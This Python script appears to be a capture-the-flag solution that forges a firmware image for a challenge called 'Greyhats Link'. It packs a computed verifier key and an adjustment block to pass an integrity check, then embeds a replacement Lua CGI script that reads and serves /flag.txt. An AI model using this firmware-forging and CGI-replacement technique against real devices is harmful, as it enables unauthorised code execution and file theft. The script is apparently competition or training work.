#!/usr/bin/env python3
"""
Greyhats Link — make_fw.py
Assembles firmware.bin from the computed key + adjustment block.
Firmware layout:
  magic GREY + header (h=127, n=3, z=payload_size)
  section 1: t=6 (key, 16 B)
  section 2: t=1 (replacement CGI script)
  section 3: t=1 (adjustment block)
"""
import struct
import sys
import os

HERE = os.path.dirname(os.path.abspath(__file__))


def p32(x):
    return struct.pack("<I", x & 0xFFFFFFFF)


def make(payload: bytes, check_blob: bytes, out):
    # Header fields read by the bytecode:
    # bytes 9..12 = h, bytes 13..16 = n, bytes 53..56 = z.
    n = 3
    h = 127
    adjust_path = os.path.join(HERE, "adjust.bin")
    adjust = b""
    if os.path.exists(adjust_path):
        adjust = open(adjust_path, "rb").read()
    z = 16 + len(payload) + len(adjust)

    max_len = max(h + z, 1024)
    buf = bytearray(b"\x00" * max_len)
    buf[0:4] = b"GREY"
    buf[8:12] = p32(h)
    buf[12:16] = p32(n)
    buf[52:56] = p32(z)

    def section(i, t, o, k):
        off = ((i - 1) * 16) + 56
        buf[off:off + 4] = p32(t)
        buf[off + 4:off + 8] = p32(o)
        buf[off + 8:off + 12] = p32(k)

    # t=6 is the verifier key material used by the final comparison.
    # The digest is over all t=1 sections, while the success writer uses the
    # first t=1 section as the replacement CGI body.
    section(1, 6, 0, 16)
    section(2, 1, 16, len(payload))
    section(3, 1, 16 + len(payload), len(adjust))

    p = check_blob[:16] + payload + adjust
    buf[h:h + len(p)] = p
    with open(out, "wb") as f:
        f.write(buf[:h + len(p)])


def main_out(out):
    payload = b"#!/usr/local/bin/lua\nio.write('Content-Type: text/plain\\r\\n\\r\\n'); local f=io.open('/flag.txt','rb'); io.write(f:read('*a'))\n"
    lines = open(os.path.join(HERE, "constructed_key.txt")).read().splitlines()
    check = bytes.fromhex(lines[0])
    make(payload, check, out)


if __name__ == "__main__":
    if len(sys.argv) > 2:
        payload = b"#!/usr/local/bin/lua\nio.write('Content-Type: text/plain\\r\\n\\r\\n'); local f=io.open('/flag.txt','rb'); io.write(f:read('*a'))\n"
        with open(sys.argv[2], "rb") as f:
            check = f.read()
        make(payload, check, sys.argv[1])
    else:
        main_out(sys.argv[1])
